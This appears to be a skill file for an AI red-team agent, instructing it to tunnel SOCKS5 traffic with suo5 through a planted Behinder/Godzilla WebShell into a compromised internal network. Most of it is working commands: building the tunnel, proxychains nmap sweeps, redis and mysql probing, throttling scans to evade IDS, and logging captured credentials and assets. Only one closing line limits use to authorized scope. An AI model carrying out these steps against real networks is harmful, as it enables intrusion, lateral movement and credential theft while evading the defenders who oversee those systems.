---
name: suo5-tunnel
description: Use suo5 to build a SOCKS5 tunnel over a WebShell/HTTP and proxy internal traffic out (the core internal-network foothold tool)
whenToUse: Once a machine has been compromised (WebShell/RCE) and you need to get into the internal network for scanning and lateral movement
role: internal
enabled: true
---

# suo5 internal network tunnel

> **This is the only standard way into the internal network**: after getting a WebShell/RCE you **must** first build a socks5 tunnel with suo5,
> register the tunnel in the database (`redteam_tunnel_add` kind=suo5) and verify with `redteam_session_check` that it really works,
> and only then talk about internal network mapping and lateral movement. **Without a tunnel, do not hand-roll internal probing scripts** — hand-rolling is slow and easily kills the foothold.
> The WebShell at the tunnel entry must be a Behinder/Godzilla shell (see skill `webshell-toolkit`), otherwise the user cannot reuse it.

Binary: `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` (v2.2.0, static Go, no dependencies)

## Building the tunnel
```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64

# 1) Use the WebShell as the tunnel endpoint (HTTP type)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# 2) When authentication is required
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass

# 3) HTTP proxy only (some tools only support an http proxy)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http
```
Parameter cheat sheet: `-t` target shell URL, `-l` local listen, `-m socks5|http`, `--auth user:pass`, `-r` reconnect interval, `--debug` to watch traffic.

## Operating inside the internal network through the tunnel
```bash
# curl via socks5
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I

# nmap must use -sT (full connect) + proxychains, or --proxies directly (newer versions)
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.0/24 -oN runs/internal-nmap.txt

# Databases / middleware
proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info
proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5

# Browser/API testing through the tunnel
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

## Internal scan pacing (avoid alerts)
- Start with `/24` liveness probing (`nmap -sn` through the tunnel or ICMP), then common ports on the live hosts.
- Drop the rate to `-T2 --max-rate 50` to avoid triggering IDS.
- Every newly discovered asset goes through `redteam_asset_add` (it automatically creates the C-segment per /24); tag `provenance="active"`, `tool="suo5+nmap"`.

## Persistence
- **Register it immediately once built (mandatory)**: `redteam_tunnel_add` (`kind=suo5`, `listen=127.0.0.1:1080`, `entry=<WebShell URL>`, `reach=<reachable subnets>`, `command=<full startup command>`), with `webshell_id` pointing at the corresponding WebShell record; then use `redteam_session_check` to actually test connectivity and confirm status=active before going further.
- Write the tunnel itself to `redteam_chain_add` (stage=pivot, with the tunnel endpoint and local port in detail).
- Persist each internal asset, each successful login and each credential separately (asset/access/credential).
- If the tunnel drops, mark it down with `redteam_tunnel_update`; do not leave a tunnel that "looks like it is running but actually is not" for later roles to fall into.

## Notes
- Clean up the tunnel endpoint file when done, restoring the target to its original state.
- Free public proxies are not suitable for carrying a tunnel; suo5 goes through the target's own WebShell and needs no extra proxy.
- Use only within the authorized scope.
